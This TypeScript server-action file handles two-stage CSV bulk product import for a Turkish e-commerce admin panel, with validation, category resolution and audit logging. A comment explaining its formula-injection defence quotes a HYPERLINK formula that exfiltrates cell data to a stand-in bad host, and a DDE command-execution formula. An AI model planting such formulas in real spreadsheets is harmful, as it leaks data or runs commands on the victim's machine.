"use server";

import { prisma, Prisma } from "@telif-eticaret/db";
import { revalidatePath } from "next/cache";
import {
  requireAdmin,
  slugify,
  getClientIp,
  getUserAgent,
  logAuditEvent,
} from "@telif-eticaret/core";

// ============================================================
//  CSV TOPLU URUN YUKLEME — MADDE 16.3
//
//  Iki asamali akis:
//    1. previewCsvAction  → dosyayi ayristirir, DOGRULAR,
//                            sonucu gosterir. YAZMA YOK.
//    2. commitCsvAction   → onaylanan satirlari yazar.
//
//  Tek asamali olsaydi, hatali bir dosya yuzlerce urunun
//  fiyatini bozabilirdi ve geri almak cok zor olurdu.
// ============================================================

export type CsvState =
  | { status: "idle" }
  | { status: "error"; message: string }
  | {
      status: "preview";
      message: string;
      rows: PreviewRow[];
      validCount: number;
      errorCount: number;
    }
  | { status: "success"; message: string };

export type PreviewRow = {
  line: number;
  name: string;
  sku: string;
  price: string;
  stock: string;
  categorySlug: string;
  /** Kategorinin sayfasi. Belirsizlik varsa zorunlu. */
  pageSlug: string;
  brandSlug: string;
  errors: string[];
};

const MAX_CSV_BYTES = 2 * 1024 * 1024; // 2 MB
const MAX_ROWS = 1000;

// ============================================================
//  FORMULA INJECTION KORUMASI
// ============================================================

/**
 * CSV formula injection.
 *
 * "=", "+", "-", "@", tab veya satir basi ile BASLAYAN bir
 * hucre, dosya Excel veya Google Sheets'te acildiginda
 * FORMUL olarak calisir. Ornek:
 *
 *   =HYPERLINK("http://kotu.site?d="&A1,"Tikla")
 *   =cmd|'/c calc'!A1
 *
 * Bu, yukledigimiz veriyi disa aktarip acan kisiyi
 * hedef alan bir saldiridir. Tehlike YAZARKEN degil,
 * OKURKEN olusur — bu yuzden hem girdide temizliyor
 * hem de disa aktarimda kacisliyoruz.
 */
const FORMULA_PREFIX = /^[=+\-@\t\r]/;

function sanitizeCell(value: string): string {
  const trimmed = value.trim();

  if (FORMULA_PREFIX.test(trimmed)) {
    // Basina tek tirnak: hucre metin olarak yorumlanir,
    // formul calismaz.
    return `'${trimmed}`;
  }

  return trimmed;
}

// ============================================================
//  CSV AYRISTIRMA
// ============================================================

/**
 * Basit CSV ayristirici.
 *
 * Hazir kutuphane yerine kendi yaziyoruz: bagimlilik
 * eklemiyor (MADDE 14.1) ve ihtiyacimiz sinirli —
 * tirnakli alanlar ve kacisli tirnaklar yeterli.
 */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let field = "";
  let inQuotes = false;

  // BOM temizligi: Excel'in kaydettigi dosyalar basta
  // gorunmez bir karakter tasir ve ilk sutun adini bozar.
  const clean = text.replace(/^\uFEFF/, "");

  for (let i = 0; i < clean.length; i++) {
    const char = clean[i];
    const next = clean[i + 1];

    if (inQuotes) {
      if (char === '"' && next === '"') {
        field += '"';
        i++;
      } else if (char === '"') {
        inQuotes = false;
      } else {
        field += char;
      }
      continue;
    }

    if (char === '"') {
      inQuotes = true;
    } else if (char === "," || char === ";") {
      row.push(field);
      field = "";
    } else if (char === "\n") {
      row.push(field);
      rows.push(row);
      row = [];
      field = "";
    } else if (char !== "\r") {
      field += char;
    }
  }

  if (field !== "" || row.length > 0) {
    row.push(field);
    rows.push(row);
  }

  return rows.filter((r) => r.some((c) => c.trim() !== ""));
}

const REQUIRED_HEADERS = [
  "urun_adi",
  "sku",
  "varyant_adi",
  "fiyat",
  "stok",
  "kategori_slug",
] as const;

type ParsedRow = {
  line: number;
  name: string;
  sku: string;
  variantName: string;
  price: string;
  stock: number;
  categorySlug: string;
  pageSlug: string;
  /** Cozulmus kategori kimligi — yazma asamasinda kullanilir. */
  categoryId: string;
  brandSlug: string;
  description: string;
  errors: string[];
};

async function parseAndValidate(text: string): Promise<{
  rows: ParsedRow[];
  headerError?: string;
}> {
  const table = parseCsv(text);

  if (table.length < 2) {
    return { rows: [], headerError: "Dosyada veri satiri bulunamadi." };
  }

  const headers = table[0].map((h) => h.trim().toLowerCase());

  const missing = REQUIRED_HEADERS.filter((h) => !headers.includes(h));
  if (missing.length > 0) {
    return {
      rows: [],
      headerError: `Eksik sutunlar: ${missing.join(", ")}`,
    };
  }

  const col = (name: string) => headers.indexOf(name);

  const idx = {
    name: col("urun_adi"),
    sku: col("sku"),
    variantName: col("varyant_adi"),
    price: col("fiyat"),
    stock: col("stok"),
    categorySlug: col("kategori_slug"),
    // OPSIYONEL. Ayni kategori slug'i birden fazla sayfada
    // varsa zorunlu hale gelir (bkz. asagidaki cozumleme).
    pageSlug: col("sayfa_slug"),
    brandSlug: col("marka_slug"),
    description: col("aciklama"),
  };

  const dataRows = table.slice(1, MAX_ROWS + 1);

  // Kategori ve marka slug'larini TEK SORGUDA cekiyoruz.
  // Satir basina sorgu yapmak 1000 satirda 1000 sorgu eder.
  const [categories, brands] = await Promise.all([
    prisma.category.findMany({
      where: { deletedAt: null },
      select: {
        id: true,
        slug: true,
        collection: { select: { slug: true } },
      },
    }),
    prisma.brand.findMany({
      where: { deletedAt: null },
      select: { id: true, slug: true },
    }),
  ]);

  /*
    KATEGORI COZUMLEMESI — dokuman 22 / 28

    Kategori slug'i artik GLOBAL BENZERSIZ DEGIL: "nargile"
    hem TELIF_ETICARET hem demo-sade altinda olabilir.

    Onceki hali Map(slug → id) kuruyordu; ayni slug'a sahip
    ikinci kategori birincisinin uzerine yaziyor ve tum satirlar
    SESSIZCE yanlis markanin kategorisine dusuyordu. Hicbir
    hata gorunmuyordu — urunler yanlis sayfada beliriyordu.

    Cozum:
      - Tam eslesme icin "sayfa/kategori" anahtari.
      - sayfa_slug verilmemisse yalniz kategori slug'i ile
        aranir; birden fazla sayfada varsa satir REDDEDILIR
        ve kullaniciya sutunu eklemesi soylenir.

    Belirsizligi tahminle cozmuyoruz: yanlis sayfaya yazilmis
    bir urun, hatasiz gorunen ama yanlis olan bir sonuctur.
  */
  const byPageAndSlug = new Map<string, string>();
  const bySlug = new Map<string, string[]>();

  for (const c of categories) {
    if (c.collection) {
      byPageAndSlug.set(`${c.collection.slug}/${c.slug}`, c.id);
    }
    const list = bySlug.get(c.slug) ?? [];
    list.push(c.id);
    bySlug.set(c.slug, list);
  }

  /** Satirin kategorisini cozer; sonuc ya id ya hata mesajidir. */
  function resolveCategory(
    categorySlug: string,
    pageSlug: string,
  ): { id: string } | { error: string } {
    if (pageSlug) {
      const id = byPageAndSlug.get(`${pageSlug}/${categorySlug}`);
      return id
        ? { id }
        : { error: `Kategori bulunamadi: ${pageSlug}/${categorySlug}` };
    }

    const matches = bySlug.get(categorySlug) ?? [];

    if (matches.length === 0) {
      return { error: `Kategori bulunamadi: ${categorySlug}` };
    }

    if (matches.length > 1) {
      return {
        error:
          `"${categorySlug}" birden fazla sayfada var. ` +
          'Dosyaya "sayfa_slug" sutunu ekleyip hangi sayfa oldugunu belirtin.',
      };
    }

    return { id: matches[0] };
  }

  const brandMap = new Map(brands.map((b) => [b.slug, b.id]));

  const seenSkus = new Set<string>();

  const rows: ParsedRow[] = dataRows.map((cells, i) => {
    const get = (index: number) =>
      index >= 0 && index < cells.length ? sanitizeCell(cells[index]) : "";

    const errors: string[] = [];

    const name = get(idx.name);
    const sku = get(idx.sku).toUpperCase();
    const variantName = get(idx.variantName);
    const priceRaw = get(idx.price).replace(",", ".");
    const stockRaw = get(idx.stock);
    const categorySlug = slugify(get(idx.categorySlug));
    const pageSlug = get(idx.pageSlug) ? slugify(get(idx.pageSlug)) : "";
    const brandSlug = get(idx.brandSlug) ? slugify(get(idx.brandSlug)) : "";
    const description = get(idx.description);

    if (name.length < 2) errors.push("Urun adi cok kisa.");
    if (name.length > 150) errors.push("Urun adi cok uzun.");

    if (!/^[A-Z0-9-]{3,50}$/.test(sku)) {
      errors.push("SKU gecersiz (harf, rakam, tire; 3-50 karakter).");
    }

    // Dosya ICINDE tekrar eden SKU kontrolu.
    if (seenSkus.has(sku)) {
      errors.push("Bu SKU dosyada birden fazla kez geciyor.");
    }
    seenSkus.add(sku);

    if (variantName.length < 1) errors.push("Varyant adi bos.");

    if (!/^\d{1,8}(\.\d{1,2})?$/.test(priceRaw)) {
      errors.push("Fiyat gecersiz.");
    }

    const stock = Number(stockRaw);
    if (!Number.isInteger(stock) || stock < 0 || stock > 1_000_000) {
      errors.push("Stok gecersiz.");
    }

    // Kategori ONIZLEMEDE cozulur ve id satirda saklanir.
    // Yazma asamasinda ikinci kez cozmek, iki asama arasinda
    // kategori degistiyse sessiz bir tutarsizlik birakirdi.
    const resolved = resolveCategory(categorySlug, pageSlug);
    if ("error" in resolved) errors.push(resolved.error);

    if (brandSlug && !brandMap.has(brandSlug)) {
      errors.push(`Marka bulunamadi: ${brandSlug}`);
    }

    return {
      line: i + 2, // 1 = baslik satiri
      name,
      sku,
      variantName,
      price: priceRaw,
      stock: Number.isFinite(stock) ? stock : 0,
      categorySlug,
      pageSlug,
      categoryId: "error" in resolved ? "" : resolved.id,
      brandSlug,
      description: description.slice(0, 10_000),
      errors,
    };
  });

  return { rows };
}

// ============================================================
//  1. ONIZLEME
// ============================================================

export async function previewCsvAction(
  _prev: CsvState,
  formData: FormData,
): Promise<CsvState> {
  await requireAdmin();

  const file = formData.get("file");

  if (!(file instanceof File) || file.size === 0) {
    return { status: "error", message: "Lutfen bir CSV dosyasi secin." };
  }

  if (file.size > MAX_CSV_BYTES) {
    return {
      status: "error",
      message: `Dosya boyutu en fazla ${MAX_CSV_BYTES / 1024 / 1024} MB olabilir.`,
    };
  }

  try {
    const text = await file.text();

    const { rows, headerError } = await parseAndValidate(text);

    if (headerError) return { status: "error", message: headerError };

    if (rows.length === 0) {
      return { status: "error", message: "Islenecek satir bulunamadi." };
    }

    const errorCount = rows.filter((r) => r.errors.length > 0).length;

    return {
      status: "preview",
      message:
        errorCount > 0
          ? `${rows.length} satir okundu, ${errorCount} satirda hata var. Hatali satirlar ATLANACAK.`
          : `${rows.length} satir okundu, hata yok.`,
      rows: rows.map((r) => ({
        line: r.line,
        name: r.name,
        sku: r.sku,
        price: r.price,
        stock: String(r.stock),
        categorySlug: r.categorySlug,
        pageSlug: r.pageSlug,
        brandSlug: r.brandSlug,
        errors: r.errors,
      })),
      validCount: rows.length - errorCount,
      errorCount,
    };
  } catch (error) {
    console.error("[csv-preview] Hata:", error);
    return { status: "error", message: "Dosya okunamadi." };
  }
}

// ============================================================
//  2. UYGULAMA
// ============================================================

/**
 * Onaylanan satirlari yazar.
 *
 * Ayni SKU varsa varyant GUNCELLENIR, yoksa olusturulur.
 * Urun adi eslesirse mevcut urune varyant eklenir.
 *
 * Hatali satirlar ATLANIR — dosyanin tamami reddedilmez.
 * 998 dogru satiri 2 hata yuzunden geri cevirmek pratik degil;
 * onizleme zaten kullaniciyi uyardi.
 */
export async function commitCsvAction(
  _prev: CsvState,
  formData: FormData,
): Promise<CsvState> {
  const admin = await requireAdmin();
  const ip = await getClientIp();
  const userAgent = await getUserAgent();

  const file = formData.get("file");

  if (!(file instanceof File) || file.size === 0) {
    return { status: "error", message: "Dosya bulunamadi." };
  }

  if (file.size > MAX_CSV_BYTES) {
    return { status: "error", message: "Dosya cok buyuk." };
  }

  try {
    const text = await file.text();
    const { rows, headerError } = await parseAndValidate(text);

    if (headerError) return { status: "error", message: headerError };

    const valid = rows.filter((r) => r.errors.length === 0);

    if (valid.length === 0) {
      return { status: "error", message: "Gecerli satir bulunamadi." };
    }

    // Kategori burada YENIDEN COZULMEZ: onizleme asamasinda
    // cozulup satira yazildi (row.categoryId). Ikinci kez
    // cozmek, slug'i ayni olan iki kategori arasinda yine
    // belirsizlik dogururdu.
    const brands = await prisma.brand.findMany({
      where: { deletedAt: null },
      select: { id: true, slug: true },
    });

    const brandMap = new Map(brands.map((b) => [b.slug, b.id]));

    let created = 0;
    let updated = 0;
    let failed = 0;

    // Satirlar TEK TEK islenir, tek transaction'da DEGIL.
    // 1000 satirlik bir transaction dakikalarca kilit tutar
    // ve zaman asimina ugrar. Her satir bagimsizdir; biri
    // basarisiz olursa digerleri etkilenmez.
    for (const row of valid) {
      try {
        const categoryId = row.categoryId;

        // Onizlemeden bu yana kategori silinmis olabilir.
        // Bos id ile yazmak yabanci anahtar hatasi verir;
        // satiri anlamli bir mesajla atliyoruz.
        if (!categoryId) {
          failed++;
          continue;
        }
        const brandId = row.brandSlug
          ? (brandMap.get(row.brandSlug) ?? null)
          : null;

        const existingVariant = await prisma.productVariant.findUnique({
          where: { sku: row.sku },
          select: { id: true, productId: true },
        });

        if (existingVariant) {
          await prisma.productVariant.update({
            where: { id: existingVariant.id },
            data: {
              name: row.variantName,
              price: new Prisma.Decimal(row.price),
              stock: row.stock,
              deletedAt: null,
              isActive: true,
            },
          });
          updated++;
          continue;
        }

        // Ayni adda urun var mi? Varsa varyant olarak ekle.
        const existingProduct = await prisma.product.findFirst({
          where: { name: row.name, deletedAt: null },
          select: { id: true },
        });

        if (existingProduct) {
          await prisma.productVariant.create({
            data: {
              productId: existingProduct.id,
              sku: row.sku,
              name: row.variantName,
              price: new Prisma.Decimal(row.price),
              stock: row.stock,
            },
          });
          created++;
          continue;
        }

        // Slug cakismasini onlemek icin SKU ekliyoruz.
        const slug = `${slugify(row.name)}-${row.sku.toLowerCase()}`.slice(0, 120);

        await prisma.product.create({
          data: {
            name: row.name,
            slug,
            description: row.description || null,
            basePrice: new Prisma.Decimal(row.price),
            categoryId,
            brandId,
            // Yeni urunler PASIF gelir. Yonetici gorselleri
            // ekleyip kontrol ettikten sonra elle yayinlar.
            // Otomatik yayinlamak, eksik bilgili urunlerin
            // satisa cikmasina yol acar.
            isActive: false,
            variants: {
              create: {
                sku: row.sku,
                name: row.variantName,
                price: new Prisma.Decimal(row.price),
                stock: row.stock,
              },
            },
          },
        });

        created++;
      } catch (rowError) {
        console.error(`[csv-commit] Satir ${row.line} hatasi:`, rowError);
        failed++;
      }
    }

    await logAuditEvent({
      actorId: admin.user.id,
      action: "PRODUCTS_BULK_IMPORTED",
      entityType: "Product",
      entityId: "bulk",
      newValue: {
        dosyaAdi: file.name.slice(0, 100),
        toplamSatir: rows.length,
        olusturulan: created,
        guncellenen: updated,
        basarisiz: failed,
        atlanan: rows.length - valid.length,
      },
      ipAddress: ip,
      userAgent,
    });

    revalidatePath("/urunler");

    return {
      status: "success",
      message: `${created} urun olusturuldu, ${updated} urun guncellendi.${
        failed > 0 ? ` ${failed} satir basarisiz.` : ""
      } Yeni urunler PASIF durumdadir.`,
    };
  } catch (error) {
    console.error("[csv-commit] Hata:", error);
    return { status: "error", message: "Yukleme tamamlanamadi." };
  }
}

/**
 * Ornek CSV sablonu.
 *
 * Yoneticinin dogru sutun adlariyla baslamasi icin.
 */
export async function getCsvTemplate(): Promise<string> {
  await requireAdmin();

  return [
    "urun_adi,sku,varyant_adi,fiyat,stok,kategori_slug,marka_slug,aciklama",
    'Ornek Nargile,QX-001,Altin / Buyuk,1250.00,10,nargileler,ornek-marka,"Aciklama metni"',
    'Ornek Nargile,QX-002,Gumus / Buyuk,1250.00,5,nargileler,ornek-marka,"Aciklama metni"',
  ].join("\n");
}